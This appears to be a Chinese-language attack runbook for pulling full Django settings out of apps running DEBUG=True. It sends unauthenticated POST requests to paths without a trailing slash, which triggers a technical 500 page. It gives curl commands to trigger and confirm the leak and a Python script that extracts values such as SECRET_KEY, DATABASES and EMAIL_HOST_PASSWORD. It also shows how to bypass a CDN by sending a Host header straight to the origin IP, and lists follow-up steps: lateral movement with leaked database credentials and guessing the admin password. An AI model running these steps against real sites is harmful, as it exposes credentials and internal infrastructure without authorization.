# Django DEBUG=True + APPEND_SLASH → RuntimeError technical 500 匿名 settings 泄露

## 0) 前置与判定链
- 目标 Django 应用 DEBUG=True（GET 任意不存在路径返回带 "Django tried these URL patterns" 的技术 404 即可初判）。
- CommonMiddleware + APPEND_SLASH=True（默认）。
- 无 Cookie / 无 Authorization / 无 CSRF token：POST 只需空 body。
- 执行机有系统代理时加 `--noproxy '*'`，否则代理自身的 5xx 页面会污染判定。

原理：请求方法不是 GET/HEAD 且路径不存在尾部斜杠时，`get_full_path_with_slash()` 在 DEBUG 下尝试用 request.body 重建 URL 并抛 RuntimeError，被 Django 异常报告器渲染为完整 technical 500 页，Settings 段与 URLconf 全量输出。

## 1) 三态基线（必须一起看）

```bash
H=reports.<domain>

# a) 带斜杠：证明端点存在且未被统一拦截（期望 200）
curl -sk -o /dev/null -w 'a) %{http_code} %{size_download}\n' https://$H/admin/

# b) 无尾斜杠 GET：APPEND_SLASH 正常重定向（期望 301 Location: https://$H/admin/）
curl -sk -D - -o /dev/null https://$H/admin | head -8

# c) 无尾斜杠 POST：主判据（期望 500 + RuntimeError at <path>）
curl -sk -X POST -H 'Content-Length: 0' -o r500.html -w 'c) %{http_code} %{size_download}\n' https://$H/admin
grep -o '<title>[^<]*</title>' r500.html
grep -c 'settings-info' r500.html
```

判据：`500` + `<title>RuntimeError at /admin</title>` + `settings-info` 段存在 + 正文里能 grep 到 `DEBUG = True`、`ALLOWED_HOSTS`、`DATABASES`。本次实测 60103B / 150 项 settings。

## 2) 解析 settings 段

```bash
python3 - <<'EOF'
import re, html
s = open('r500.html', encoding='utf-8', errors='replace').read()
blk = s.split('id="settings-info"')[-1][:200000]
txt = html.unescape(re.sub('<[^>]+>', '', blk))
for k in ('DEBUG','ALLOWED_HOSTS','DATABASES','SESSION_ENGINE','SESSION_COOKIE_NAME','REST_FRAMEWORK','SECRET_KEY','EMAIL_HOST_PASSWORD','Python Path','Django Version'):
    for m in re.finditer(re.escape(k) + r'[^\n]{0,400}', txt):
        print(m.group(0)[:400])
EOF
```

重点关注：`DATABASES.HOST/NAME/USER/PORT`（RDS 或内网 PG 端点）、`ALLOWED_HOSTS`（内部源站域名，供 Host 头直连）、`REST_FRAMEWORK`（是否 AllowAny）、`Python Path`（代码部署路径）、`Django/Python Version`。

## 3) 绕过前置 CDN 打源站

拿到 `ALLOWED_HOSTS` 里的内部域名或 EB 源站域名后，配合已探测到的源站 IP：

```bash
curl -sk -H "Host: $H" -X POST -H 'Content-Length: 0' \
  -o o500.html -w 'origin %{http_code} %{size_download}\n' https://<ORIGIN_IP>/admin
grep -o '<title>[^<]*</title>' o500.html
```

TLS 证书过期/CN 不匹配时加 `-k`。若 CDN 已缓存或拦截 POST，直连源站通常照旧回 500 调试页。

## 4) 阴性对照（排除「站点普遍泄露」的误报）

```bash
curl -sk -o nf.html -w '404 %{http_code} %{size_download}\n' https://$H/zzq-nonexistent-9640
```

技术 404 页只含 URLconf、无 `settings-info` 段 —— 说明 settings 泄露的唯一来源是 500 异常页。

## 5) 失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 400 DisallowedHost | 请求 Host 不在 ALLOWED_HOSTS；改用真实域名或 `-H 'Host: <allowed>'` |
| 500 且仅几十字节 / 纯文本 | DEBUG=False，或前置反代替换了错误页 |
| 403 / 412 / 人机校验 | WAF 拦 POST；换 GET 触发别的异常、直连源站 |
| 301 到别的域名 | 处于 HTTPS 强制跳转；跟随 `-L` 后用最终 host |
| 代理返回 502/504 | 加 `--noproxy '*'` 直连 |

## 6) 后续利用面（本条件未开展，仅记录）
- 拿到 DB 端点 + 用户名后配合其它泄露的口令面（.env、Git、备份）横向。
- `/admin/` 登录页匿名可达 → 弱口令/默认口令尝试用独立条目，勿在本条目内混做。
- SECRET_KEY 被掩码，不影响本方法定性；绕过掩码需另找配置泄露点。